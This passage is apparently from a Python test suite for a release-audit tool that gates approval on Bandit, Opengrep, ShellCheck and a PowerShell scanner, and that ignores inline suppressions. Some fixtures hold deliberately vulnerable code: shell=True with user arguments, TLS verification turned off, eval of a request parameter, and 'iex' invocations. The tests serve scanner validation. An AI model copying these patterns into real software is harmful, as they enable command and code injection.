            self.assert_status(self.cli("export", "--verify"), "FAIL")
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "bandit-b602")

            self.assert_status(self.review("a\nVerified updated synthetic false positive.\n")[:2], "PASS")
            self.assert_status(self.cli("export", "--verify"), "PASS")
            self.prepare()

    def test_bandit_validates_reports_and_classifies_findings(self):
        (self.repo / "app.py").write_text("print('synthetic fixture')\n" * 8)
        self.testbed.commit("Add Bandit fixture")
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        for report, code, expected in [
            (self.bandit_report(), 1, ("FAIL", "scanner-findings", 1)),
            (self.bandit_report(issue_severity="LOW"), 1, ("PASS", None, 1)),
            (self.bandit_report(issue_confidence="LOW"), 1, ("PASS", None, 1)),
            ({"errors": [], "results": []}, 0, ("PASS", None, 0)),
            ({"errors": [], "results": []}, 1, ("INCOMPLETE", "scanner-exit-code", None)),
            ({"errors": [{"filename": "CLONE/py2.py", "reason": "syntax error"}], "results": []}, 0, ("INCOMPLETE", "scanner-error", None)),
            (self.bandit_report(filename="/elsewhere/app.py"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.bandit_report(issue_severity="SEVERE"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.bandit_report(line_number="8"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.bandit_report(issue_severity=["HIGH"]), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.bandit_report(issue_confidence={"HIGH": 1}), 1, ("INCOMPLETE", "scanner-report", None)),
            ("not json", 0, ("INCOMPLETE", "scanner-report", None)),
            ({"results": []}, 0, ("INCOMPLETE", "scanner-report", None)),
            ({"errors": [], "results": "invalid"}, 0, ("INCOMPLETE", "scanner-report", None)),
            ({"errors": [], "results": [], "metrics": None}, 0, ("INCOMPLETE", "scanner-report", None)),
        ]:
            with self.subTest(expected=expected, report=report), self.which_bandit(self.fake_bandit(report, code)):
                result = workflow.scan_export(attempt, "bandit", receipt, 300, self.repo)
            self.assertEqual((result["outcome"], result.get("reason")), expected[:2])
            self.assertEqual(result["version"], "bandit 1.9.4")
            if expected[2] is not None:
                self.assertEqual(len(result["findings"]), expected[2])
        with self.which_bandit(self.fake_bandit(self.bandit_report(), 1)):
            [finding] = workflow.scan_export(attempt, "bandit", receipt, 300, self.repo)["findings"]
        self.assertEqual(finding, {"test_id": "B602", "test_name": "subprocess_popen_with_shell_equals_true", "path": "app.py",
                                   "line": 8, "severity": "HIGH", "confidence": "HIGH"})
        with self.which_bandit(self.fake_bandit(self.bandit_report(), 1, version="1.7.10")):
            self.assertEqual(workflow.scan_export(attempt, "bandit", receipt, 300, self.repo)["reason"], "scanner-version")
        with patch.object(workflow.shutil, "which", return_value=None):
            self.assertEqual(workflow.scan_export(attempt, "bandit", receipt, 300, self.repo)["reason"], "scanner-missing")

    def test_export_with_bandit_reports_advisories_and_still_approves(self):
        (self.repo / "app.py").write_text("print('synthetic fixture')\n" * 8)
        self.testbed.commit("Add Bandit fixture")
        stderr = io.StringIO()
        with self.fake_scanners(), self.which_bandit(self.fake_bandit(self.bandit_report(issue_severity="LOW"), 1)), redirect_stderr(stderr):
            attempt = self.export(("bandit", "gitleaks"), fake=False)
        self.assertIn("appsec: Bandit findings in @export (B602)", stderr.getvalue())
        [result] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "bandit"]
        self.assertEqual((result["outcome"], [f["test_id"] for f in result["findings"]]), ("PASS", ["B602"]))
        appsec = next(c for c in workflow.read_json(attempt / "report.json")["coverage"]["categories"]
                      if c["category"] == "application security")
        self.assertEqual(appsec["status"], "checked")
        self.prepare()
        [binding] = [b for b in workflow.read_json(self.run / "approval.json")["scanners"] if b["name"] == "bandit"]
        self.assertEqual(binding["result_sha256"], rc.sha256(rc.canonical_json(result)))

    def test_export_reports_incomplete_bandit_coverage_when_python_files_were_not_scanned(self):
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            check = self.assert_status(self.cli("check", "--verify"), "PASS")
        check_report = workflow.read_json(self.run / check["report"])
        appsec = next(c for c in check_report["coverage"]["categories"] if c["category"] == "application security")
        self.assertEqual(appsec["status"], "not run")
        report = {"errors": [], "results": [], "metrics": {"_totals": {}}}
        with self.which_bandit(self.fake_bandit(report, 0)), patch.object(rc, "verify", side_effect=verified):
            export = self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
        export_report = workflow.read_json(self.run / export["report"])
        appsec = next(c for c in export_report["coverage"]["categories"] if c["category"] == "application security")
        self.assertEqual(appsec["status"], "incomplete")
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "coverage-required")

    def test_opengrep_classifies_findings_and_rejects_incomplete_reports(self):
        (self.repo / "app.js").write_text("export const read = req => eval(req.query.x);\n")
        self.testbed.commit("Add JavaScript scanner fixture")
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        binary = self.root / "opengrep"
        for severity, path, errors, expected in [
            ("ERROR", "app.js", [], ("FAIL", "scanner-findings")),
            ("WARNING", "app.js", [], ("PASS", None)),
            ("UNKNOWN", "app.js", [], ("INCOMPLETE", "scanner-report")),
            ("ERROR", "../outside.js", [], ("INCOMPLETE", "scanner-report")),
            ("ERROR", "app.js", [{"type": "ParseError"}], ("INCOMPLETE", "scanner-error")),
        ]:
            row = {"check_id": "javascript-dynamic-eval", "path": path, "start": {"line": 1, "col": 28},
                   "extra": {"severity": severity, "message": "private scanner output"}}
            report = {"results": [row], "errors": errors, "paths": {"scanned": ["app.js"]}}
            binary.write_text("#!" + sys.executable + "\nimport pathlib, sys\n"
                              'if sys.argv[1:] == ["--version"]:\n print("1.33.1"); sys.exit(0)\n'
                              'pathlib.Path(sys.argv[sys.argv.index("--output") + 1]).write_text('
                              + repr(json.dumps(report)) + ")\nsys.exit(1)\n")
            binary.chmod(0o700)
            with self.subTest(severity=severity, path=path, errors=errors), patch.object(workflow.shutil, "which", return_value=str(binary)):
                result = workflow.scan_export(attempt, "opengrep", receipt, 60, self.repo)
                self.assertEqual((result["outcome"], result.get("reason")), expected, result)
                if expected[0] != "INCOMPLETE":
                    self.assertEqual(result["findings"], [{"rule_id": "javascript-dynamic-eval", "path": "app.js",
                                                           "line": 1, "severity": severity}])
                self.assertNotIn("private scanner output", json.dumps(result))

    @unittest.skipUnless(shutil.which("bandit"), "bandit is not installed")
    def test_real_bandit_reports_insecure_patterns_despite_suppressions(self):
        (self.repo / "app.py").write_text(
            "import subprocess\nimport sys\n\nimport requests\n\n\n"
            "def run(command):\n    return subprocess.run(command, shell=True)\n\n\n"
            "def fetch(url):\n    return requests.get(url, verify=False, timeout=5)  # nosec\n\n\n"
            "run(sys.argv[1])\n")
        (self.repo / ".bandit").write_text("[bandit]\nskips = B602,B501\n")
        self.testbed.commit("Add insecure patterns")
        stderr = io.StringIO()
        with self.which_bandit(REAL_BANDIT), patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
            self.assert_status(self.cli("plan", "--scanner", "bandit", "--scanner", "gitleaks"), "PASS")
            exported = self.assert_status(self.cli("export", "--verify"), "FAIL")
        self.assertEqual(exported["scanners"], [{"name": "bandit", "outcome": "FAIL"}, {"name": "gitleaks", "outcome": "PASS"},
                                                {"name": "trufflehog", "outcome": "PASS"}])
        attempt = self.run / "attempts" / exported["attempt"]
        self.assertTrue((attempt / "export" / ".bandit").is_file())
        [result] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "bandit"]
        found = {(f["test_id"], f["path"], f["line"], f["severity"]) for f in result["findings"]}
        self.assertLessEqual({("B602", "app.py", 8, "HIGH"), ("B501", "app.py", 12, "HIGH")}, found)
        self.assertIn("B501", stderr.getvalue())
        self.assertIn("B602", stderr.getvalue())
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "bandit-b501")

    def fake_shellcheck(self, report, code, version="0.11.0", *, binary=None):
        binary = binary or self.root / "shellcheck"
        binary.write_text('#!' + sys.executable + '\nimport json, sys\nargs = sys.argv[1:]\n'
                          'if args == ["--version"]:\n'
                          ' print("ShellCheck - shell script analysis tool\\nversion: ' + version + '\\nlicense: GPLv3"); sys.exit(0)\n'
                          'if args == ["--help"]:\n'
                          ' print("  -f FORMAT  --format=FORMAT\\n             --norc"); sys.exit(0)\n'
                          'assert "--norc" in args and "--format=json1" in args\n'
                          'assert "--" in args and len(args) > args.index("--") + 1\n'
                          'print(' + repr(report if isinstance(report, str) else json.dumps(report)) + ')\n'
                          'sys.exit(' + str(code) + ')\n')
        binary.chmod(0o700)
        return binary

    def shellcheck_report(self, **overrides):
        row = {"file": "install.sh", "line": 2, "endLine": 2, "column": 6, "endColumn": 10,
               "level": "warning", "code": 2154, "message": "private scanner output", "fix": None}
        return {"comments": [{**row, **overrides}]}

    def which_shellcheck(self, binary):
        real = shutil.which
        return patch.object(workflow.shutil, "which",
                            side_effect=lambda name, *a, **k: (str(binary) if binary is not None else None)
                            if name == "shellcheck" else real(name, *a, **k))

    def test_shellcheck_routing_and_unsupported_languages_fail_closed(self):
        self.assertEqual(workflow.scanner_requirements(["app.py", "install.sh"])[0],
                         ["bandit", "gitleaks", "shellcheck", "trufflehog"])
        self.assertEqual(workflow.scanner_requirements(["scripts/setup.bash"])[0],
                         ["gitleaks", "shellcheck", "trufflehog"])
        self.assertEqual(workflow.scanner_requirements(["app.js", "install.sh"])[0],
                         ["gitleaks", "opengrep", "shellcheck", "trufflehog"])
        self.assertEqual(workflow.scanner_requirements(["main.go", "install.sh"])[0],
                         ["gitleaks", "opengrep", "shellcheck", "trufflehog"])

        (self.repo / "install.sh").write_text('#!/bin/sh\necho "ok"\n')
        (self.repo / "main.go").write_text("package main\nfunc main() {}\n")
        self.testbed.commit("Add shell and Go fixtures")
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        opengrep = self.root / "opengrep"
        opengrep.write_text("#!" + sys.executable + "\nimport json, pathlib, sys\n"
                            'if sys.argv[1:] == ["--version"]:\n print("1.33.1"); sys.exit(0)\n'
                            'pathlib.Path(sys.argv[sys.argv.index("--output") + 1]).write_text('
                            'json.dumps({"results": [], "errors": [], "paths": {"scanned": []}}))\nsys.exit(0)\n')
        opengrep.chmod(0o700)
        with patch.object(workflow.shutil, "which", return_value=str(opengrep)):
            result = workflow.scan_export(attempt, "opengrep", receipt, 60, self.repo)
        self.assertEqual((result["outcome"], result.get("reason")), ("INCOMPLETE", "scanner-language-unsupported"))

    def test_shellcheck_validates_reports_and_classifies_findings(self):
        attempt_no_sh = self.export()
        receipt_no_sh = workflow.read_json(attempt_no_sh / "receipt.json")
        with self.which_shellcheck(self.fake_shellcheck({"comments": []}, 0)):
            no_sh = workflow.scan_export(attempt_no_sh, "shellcheck", receipt_no_sh, 60, self.repo)
        self.assertEqual((no_sh["outcome"], no_sh["coverage"], no_sh["findings"]), ("PASS", "not supported", []))

        (self.repo / "install.sh").write_text('#!/bin/sh\necho "$1"\n')
        self.testbed.commit("Add shell fixture")
        attempt = self.export(run="second")
        receipt = workflow.read_json(attempt / "receipt.json")
        for report, code, expected in [
            (self.shellcheck_report(level="error", code=1073), 1, ("FAIL", "scanner-findings", 1)),
            (self.shellcheck_report(level="warning"), 1, ("FAIL", "scanner-findings", 1)),
            (self.shellcheck_report(level="info", code=2086), 1, ("PASS", None, 1)),
            (self.shellcheck_report(level="style", code=2006), 1, ("PASS", None, 1)),
            ({"comments": []}, 0, ("PASS", None, 0)),
            ({"comments": []}, 1, ("INCOMPLETE", "scanner-exit-code", None)),
            ({"comments": []}, 2, ("INCOMPLETE", "scanner-exit-code", None)),
            (self.shellcheck_report(file="../outside.sh"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(file="README.md"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(level="fatal"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(code="2154"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(code=True), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(line="2"), 1, ("INCOMPLETE", "scanner-report", None)),
            (self.shellcheck_report(column=0), 1, ("INCOMPLETE", "scanner-report", None)),
            ("not json", 0, ("INCOMPLETE", "scanner-report", None)),
            ({}, 0, ("INCOMPLETE", "scanner-report", None)),
            ({"comments": "invalid"}, 0, ("INCOMPLETE", "scanner-report", None)),
        ]:
            with self.subTest(expected=expected, report=report, code=code), \
                    self.which_shellcheck(self.fake_shellcheck(report, code)):
                result = workflow.scan_export(attempt, "shellcheck", receipt, 60, self.repo)
            self.assertEqual((result["outcome"], result.get("reason")), expected[:2], result)
            self.assertEqual(result["version"], "version: 0.11.0")
            self.assertNotIn("private scanner output", json.dumps(result))
            if expected[2] is not None:
                self.assertEqual(len(result["findings"]), expected[2])
        with self.which_shellcheck(self.fake_shellcheck(self.shellcheck_report(), 1)):
            [finding] = workflow.scan_export(attempt, "shellcheck", receipt, 60, self.repo)["findings"]
        self.assertEqual(finding, {"rule_id": "SC2154", "path": "install.sh", "line": 2, "column": 6, "severity": "warning"})
        with self.which_shellcheck(self.fake_shellcheck(self.shellcheck_report(), 1, version="0.7.2")):
            self.assertEqual(workflow.scan_export(attempt, "shellcheck", receipt, 60, self.repo)["reason"], "scanner-version")
        with self.which_shellcheck(None):
            self.assertEqual(workflow.scan_export(attempt, "shellcheck", receipt, 60, self.repo)["reason"], "scanner-missing")

    def test_shellcheck_missing_binary_blocks_export_and_approval(self):
        (self.repo / "install.sh").write_text('#!/bin/sh\necho "ok"\n')
        self.testbed.commit("Add shell script")
        with self.which_shellcheck(None), patch.object(rc, "verify", side_effect=verified):
            planned = self.assert_status(self.cli("plan"), "PASS")
            self.assertEqual(planned["required_scanners"], ["bandit", "gitleaks", "shellcheck", "trufflehog"])
            exported = self.assert_status(self.cli("export", "--verify"), "INCOMPLETE")
        self.assertIn({"name": "shellcheck", "outcome": "INCOMPLETE"}, exported["scanners"])
        attempt = self.run / "attempts" / exported["attempt"]
        [scan] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "shellcheck"]
        self.assertEqual((scan["outcome"], scan["reason"]), ("INCOMPLETE", "scanner-missing"))
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "coverage-required")
        self.assertFalse((self.run / "approval.json").exists())

    def test_shellcheck_blocking_finding_requires_exact_review_and_binds_artifacts(self):
        script = self.repo / "install.sh"
        script.write_text('#!/bin/sh\necho "$foo"\n')
        self.testbed.commit("Add shell script with warning")
        shellcheck = self.fake_shellcheck(self.shellcheck_report(), 1)
        with self.which_shellcheck(shellcheck), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan"), "PASS")
            initial = self.assert_status(self.cli("export", "--verify"), "FAIL", "shellcheck-sc2154")
            self.assertEqual(initial["outstanding_findings"], 1)
            self.assertIn({"name": "shellcheck", "outcome": "FAIL"}, initial["scanners"])
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")
            self.assertFalse((self.run / "approval.json").exists())
            self.assertFalse((self.run / "release.git").exists())

            reviewed = self.assert_status(self.review("a\nVerified synthetic shellcheck false positive.\n")[:2], "PASS")
            self.assertEqual(reviewed["decisions"], {"approve": 1})
            passed = self.assert_status(self.cli("export", "--verify"), "PASS")
            attempt = self.run / "attempts" / passed["attempt"]
            self.assertIn("shellcheck | PASS | candidate shell source", (attempt / "report.md").read_text())

            self.fake_shellcheck(self.shellcheck_report(column=12), 1, binary=shellcheck)
            self.assert_status(self.cli("export", "--verify"), "FAIL", "shellcheck-sc2154")
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")

            self.fake_shellcheck(self.shellcheck_report(), 1, binary=shellcheck)
            self.assert_status(self.cli("export", "--verify"), "PASS")
            script.write_text(script.read_text() + "\n")
            self.testbed.commit("Change shell fixture bytes")
            self.assert_status(self.cli("export", "--verify"), "FAIL", "shellcheck-sc2154")
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")

            self.assert_status(self.review("a\nVerified updated synthetic shellcheck false positive.\n")[:2], "PASS")
            self.assert_status(self.cli("export", "--verify"), "PASS")
            self.prepare()

    def test_shellcheck_advisory_findings_report_and_still_approve(self):
        (self.repo / "install.sh").write_text('#!/bin/sh\necho $1\n')
        self.testbed.commit("Add shell script with advisory finding")
        stderr = io.StringIO()
        with self.which_shellcheck(self.fake_shellcheck(self.shellcheck_report(level="info", code=2086), 1)), \
                patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
            self.assert_status(self.cli("plan"), "PASS")
            exported = self.assert_status(self.cli("export", "--verify"), "PASS")
        self.assertIn("appsec: ShellCheck findings in @export (SC2086); see scanners.json", stderr.getvalue())
        attempt = self.run / "attempts" / exported["attempt"]
        [result] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "shellcheck"]
        self.assertEqual((result["outcome"], [f["rule_id"] for f in result["findings"]]), ("PASS", ["SC2086"]))
        appsec = next(c for c in workflow.read_json(attempt / "report.json")["coverage"]["categories"]
                      if c["category"] == "application security")
        self.assertEqual(appsec["status"], "checked")
        self.assertIn("ShellCheck: checked", appsec["detail"])
        self.prepare()
        [binding] = [b for b in workflow.read_json(self.run / "approval.json")["scanners"] if b["name"] == "shellcheck"]
        self.assertEqual(binding["result_sha256"], rc.sha256(rc.canonical_json(result)))

    @unittest.skipUnless(REAL_SHELLCHECK, "shellcheck is not installed")
    def test_real_shellcheck_blocks_findings_despite_shellcheckrc_and_passes_clean_python_and_shell_repo(self):
        script = self.repo / "install.sh"
        script.write_text('#!/bin/sh\necho "$unassigned_var"\n')
        (self.repo / ".shellcheckrc").write_text("disable=SC2154\n")
        self.testbed.commit("Add shell script with warning and .shellcheckrc suppression")
        stderr = io.StringIO()
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified), redirect_stderr(stderr):
            planned = self.assert_status(self.cli("plan", "--scanner", "shellcheck"), "PASS")
            self.assertEqual(planned["required_scanners"], ["bandit", "gitleaks", "shellcheck", "trufflehog"])
            failed = self.assert_status(self.cli("export", "--verify"), "FAIL", "shellcheck-sc2154")
        self.assertEqual(failed["scanners"], [{"name": "bandit", "outcome": "PASS"}, {"name": "gitleaks", "outcome": "PASS"},
                                              {"name": "shellcheck", "outcome": "FAIL"}, {"name": "trufflehog", "outcome": "PASS"}])
        attempt = self.run / "attempts" / failed["attempt"]
        self.assertTrue((attempt / "export" / ".shellcheckrc").is_file())
        [scan] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "shellcheck"]
        self.assertIn(("SC2154", "install.sh", 2, "warning"),
                      {(f["rule_id"], f["path"], f["line"], f["severity"]) for f in scan["findings"]})
        self.assertIn("SC2154", stderr.getvalue())
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")

        script.write_text('#!/bin/sh\nset -eu\nprintf "%s\\n" "ok"\n')
        (self.repo / "scripts").mkdir()
        (self.repo / "scripts/helper.bash").write_text('#!/usr/bin/env bash\nset -euo pipefail\necho "clean"\n')
        self.testbed.commit("Fix shell script and add clean bash script")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            clean_plan = self.assert_status(self.cli("plan", run="clean"), "PASS")
            self.assertEqual(clean_plan["required_scanners"], ["bandit", "gitleaks", "shellcheck", "trufflehog"])
            clean_export = self.assert_status(self.cli("export", "--verify", run="clean"), "PASS")
            self.assertEqual(clean_export["scanners"], [{"name": name, "outcome": "PASS"}
                                                        for name in ("bandit", "gitleaks", "shellcheck", "trufflehog")])
            approved = self.assert_status(self.cli("approve", *self.target_flags(), run="clean"), "PASS")
        self.assertEqual([s["name"] for s in approved["scanners"]], ["bandit", "gitleaks", "shellcheck", "trufflehog"])

    def test_neutralize_shellcheck_directives_strips_disable_and_preserves_lines_and_shell(self):
        source = (
            b"#!/bin/sh\n"
            b"# shellcheck disable=SC2154\n"
            b"  #shellcheck disable='SC2154' disable=\"SC2086\" # note\n"
            b"# shellcheck shell=sh disable=SC2154\n"
            b"# shellcheck disable=all shell=bash # keep\r\n"
            b"echo ok; # shellcheck disable=SC2154\n"
            b"if true; then # shellcheck disable=SC2154\n"
            b'echo "# shellcheck disable=SC2154"\n'
            b"# shellcheck extended-analysis=false\n"
            b"# shellcheck shell=sh\n"
        )
        expected = (
            b"#!/bin/sh\n"
            b"#\n"
            b"  #\n"
            b"# shellcheck shell=sh\n"
            b"# shellcheck shell=bash # keep\r\n"
            b"echo ok; #\n"
            b"if true; then #\n"
            b'echo "# shellcheck disable=SC2154"\n'
            b"#\n"
            b"# shellcheck shell=sh\n"
        )
        neutralized = workflow.neutralize_shellcheck_directives(source)
        self.assertEqual(neutralized, expected)
        self.assertEqual(len(neutralized.splitlines()), len(source.splitlines()))

        multiline = (
            b"#!/bin/sh\n"
            b"printf '%s\\n' 'first\n"
            b"# shellcheck disable=SC2154'\n"
            b'msg="first\n'
            b'# shellcheck disable=SC2154"\n'
            b"cat <<'EOF'\n"
            b"# shellcheck disable=SC2154\n"
            b"EOF\n"
            b"cat <<-EOF2\n"
            b"\t# shellcheck disable=SC2154\n"
            b"\tEOF2\n"
            b"x=$((1 << 2))\n"
            b"# shellcheck disable=SC2154\n"
            b'echo "$x"\n'
            b"cat <<< 'hello'\n"
            b"# shellcheck disable=SC2154\n"
            b"y=$(((1+(2)) << 3))\n"
            b"# shellcheck disable=SC2154\n"
            b'echo "$y"\n'
        )
        expected_multiline = (
            b"#!/bin/sh\n"
            b"printf '%s\\n' 'first\n"
            b"# shellcheck disable=SC2154'\n"
            b'msg="first\n'
            b'# shellcheck disable=SC2154"\n'
            b"cat <<'EOF'\n"
            b"# shellcheck disable=SC2154\n"
            b"EOF\n"
            b"cat <<-EOF2\n"
            b"\t# shellcheck disable=SC2154\n"
            b"\tEOF2\n"
            b"x=$((1 << 2))\n"
            b"#\n"
            b'echo "$x"\n'
            b"cat <<< 'hello'\n"
            b"#\n"
            b"y=$(((1+(2)) << 3))\n"
            b"#\n"
            b'echo "$y"\n'
        )
        self.assertEqual(workflow.neutralize_shellcheck_directives(multiline), expected_multiline)

    @unittest.skipUnless(REAL_SHELLCHECK, "shellcheck is not installed")
    def test_real_shellcheck_preserves_multiline_strings_and_heredocs_containing_directives(self):
        (self.repo / "multiline.sh").write_text(
            "#!/bin/sh\n"
            "printf '%s\\n' 'first\n"
            "# shellcheck disable=SC2154'\n"
            'msg="double\n'
            '# shellcheck disable=SC2154"\n'
            'printf \'%s\\n\' "$msg"\n'
            "cat <<'EOF'\n"
            "# shellcheck disable=SC2154\n"
            "EOF\n"
            "cat <<-EOF2\n"
            "\t# shellcheck disable=SC2154\n"
            "\tEOF2\n"
        )
        self.testbed.commit("Add clean multiline string and heredoc shell fixture")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan"), "PASS")
            passed = self.assert_status(self.cli("export", "--verify"), "PASS")
            self.assertIn({"name": "shellcheck", "outcome": "PASS"}, passed["scanners"])
            self.prepare()

        (self.repo / "after_quote.sh").write_text(
            "#!/bin/sh\n"
            "printf '%s\\n' 'first\n"
            "# shellcheck disable=SC2154'\n"
            "# shellcheck disable=SC2154\n"
            'echo "$unassigned_after_quote"\n'
        )
        self.testbed.commit("Add real inline disable directive after closed multiline string")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan", run="after-quote"), "PASS")
            failed = self.assert_status(self.cli("export", "--verify", run="after-quote"), "FAIL", "shellcheck-sc2154")
            self.assertIn({"name": "shellcheck", "outcome": "FAIL"}, failed["scanners"])
            attempt = workflow.run_directory(self.repo, "after-quote") / "attempts" / failed["attempt"]
            [scan] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "shellcheck"]
            self.assertIn(("SC2154", "after_quote.sh", 5, "warning"),
                          {(f["rule_id"], f["path"], f["line"], f["severity"]) for f in scan["findings"]})

        (self.repo / "herestring.bash").write_text(
            "#!/usr/bin/env bash\n"
            "cat <<< 'hello'\n"
            "# shellcheck disable=SC2154\n"
            'echo "$missing"\n'
        )
        (self.repo / "nested_arith.sh").write_text(
            "#!/bin/sh\n"
            "x=$(((1+(2)) << 3))\n"
            'printf \'%s\\n\' "$x"\n'
            "# shellcheck disable=SC2154\n"
            'echo "$missing"\n'
        )
        self.testbed.commit("Add here-string and nested arithmetic shift fixtures with inline disable")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan", run="lexer-edges"), "PASS")
            failed_edges = self.assert_status(self.cli("export", "--verify", run="lexer-edges"), "FAIL", "shellcheck-sc2154")
            attempt_edges = workflow.run_directory(self.repo, "lexer-edges") / "attempts" / failed_edges["attempt"]
            [scan_edges] = [r for r in workflow.read_json(attempt_edges / "scanners.json") if r["name"] == "shellcheck"]
            found_edges = {(f["rule_id"], f["path"], f["line"], f["severity"]) for f in scan_edges["findings"]}
            self.assertIn(("SC2154", "herestring.bash", 4, "warning"), found_edges)
            self.assertIn(("SC2154", "nested_arith.sh", 5, "warning"), found_edges)

    @unittest.skipUnless(REAL_SHELLCHECK, "shellcheck is not installed")
    def test_real_shellcheck_ignores_inline_disable_directives_until_triage_or_fix(self):
        script = self.repo / "-install.sh"
        script.write_text('#!/bin/sh\n# shellcheck disable=SC2154\necho "$unassigned_var"\n')
        dialect = self.repo / "lib.sh"
        dialect.write_text('# shellcheck shell=sh disable=SC2154\necho "$other_unassigned"\n')
        self.testbed.commit("Add shell scripts with inline shellcheck disable directives")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan"), "PASS")
            failed = self.assert_status(self.cli("export", "--verify"), "FAIL", "shellcheck-sc2154")
            self.assertIn({"name": "shellcheck", "outcome": "FAIL"}, failed["scanners"])
            attempt = self.run / "attempts" / failed["attempt"]
            [scan] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "shellcheck"]
            found = {(f["rule_id"], f["path"], f["line"], f["severity"]) for f in scan["findings"]}
            self.assertIn(("SC2154", "-install.sh", 3, "warning"), found)
            self.assertIn(("SC2154", "lib.sh", 2, "warning"), found)
            self.assertNotIn("SC2148", {f["rule_id"] for f in scan["findings"]})
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")
            self.assertFalse((self.run / "approval.json").exists())

            reviewed = self.assert_status(
                self.review("a\nVerified -install.sh false positive.\na\nVerified lib.sh false positive.\n")[:2],
                "PASS",
            )
            self.assertEqual(reviewed["decisions"], {"approve": 2})
            self.assert_status(self.cli("export", "--verify"), "PASS")
            self.prepare()

        script.write_text('#!/bin/sh\nset -eu\nprintf "%s\\n" "ok"\n')
        dialect.write_text('# shellcheck shell=sh\nprintf "%s\\n" "ok"\n')
        self.testbed.commit("Fix shell scripts without inline suppressions")
        with self.which_shellcheck(REAL_SHELLCHECK), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan", run="fixed"), "PASS")
            self.assert_status(self.cli("export", "--verify", run="fixed"), "PASS")
            self.assert_status(self.cli("approve", *self.target_flags(), run="fixed"), "PASS")

    def test_powershell_scanner_catches_each_vulnerability_class_through_lexer_evasions(self):
        for source, rule in POWERSHELL_VULNERABLE.items():
            with self.subTest(source=source):
                self.assertIn(rule, {f[0] for f in workflow.powershell_scan(source.encode())})

    def test_powershell_scanner_ignores_comments_and_string_text_and_passes_clean_installer(self):
        for source in [*POWERSHELL_CLEAN, WINDOWS_INSTALLER, WINDOWS_INSTALLER.replace("\n", "\r\n")]:
            with self.subTest(source=source):
                self.assertEqual(workflow.powershell_scan(source.encode()), [])

    def test_powershell_scanner_reports_source_positions_and_fails_closed_on_unreadable_input(self):
        source = "<#\nblock\n#>\n$s = @'\ntext\n'@\nWrite-Host \"ok\"\n  iex $x\n"
        self.assertEqual(workflow.powershell_scan(source.encode()), [("powershell-invoke-expression", 8, 3)])
        self.assertEqual(workflow.powershell_scan(b"\xef\xbb\xbfWrite-Host `\n  ok; iex $x"),
                         [("powershell-invoke-expression", 2, 7)])
        self.assertEqual(workflow.powershell_scan("iex $x".encode("utf-16")), [("powershell-invoke-expression", 1, 1)])
        undecodable = [("powershell-undecodable", 1, 1)]
        for raw in [b"\x93iex\x94 $x", b"Write-Host ok\n\x81", b"\xff\xfeiex", "iex $x".encode("utf-16-le"),
                    b"Write-Host \xed\xa0\x80"]:
            with self.subTest(raw=raw):
                self.assertEqual(workflow.powershell_scan(raw), undecodable)
        self.assertEqual(workflow.powershell_scan(b"Write-Host 'ok'\n  Write-Host (1\n"), [("powershell-unbalanced", 2, 14)])
        with self.assertRaises(rc.AuditError) as raised:
            workflow.powershell_scan(b"iex $x", monotonic() - 1)
        self.assertEqual(str(raised.exception), "scanner-timeout")

    def test_powershell_scanner_is_linear_on_long_runs_and_caps_file_size(self):
        runs = [b"Write-Host a" + b"\n" * 1_500_000 + b"| iex $x", b"Write-Host (" + b" \t\n" * 500_000 + b")\niex $x",
                b"$s = '" + b" " * 1_500_000 + b"'\niex $x", b"powershell -ep" + b" " * 1_500_000 + b"x\niex $x"]
        for raw in runs:
            with self.subTest(size=len(raw)):
                started = monotonic()
                self.assertIn("powershell-invoke-expression", {f[0] for f in workflow.powershell_scan(raw)})
                self.assertLess(monotonic() - started, 20)
        repeated = b"$p = Join-Path a b\nWrite-Host " + b"$p " * 300_000 + b"\n& $p --version"
        started = monotonic()
        self.assertEqual(workflow.powershell_scan(repeated), [])
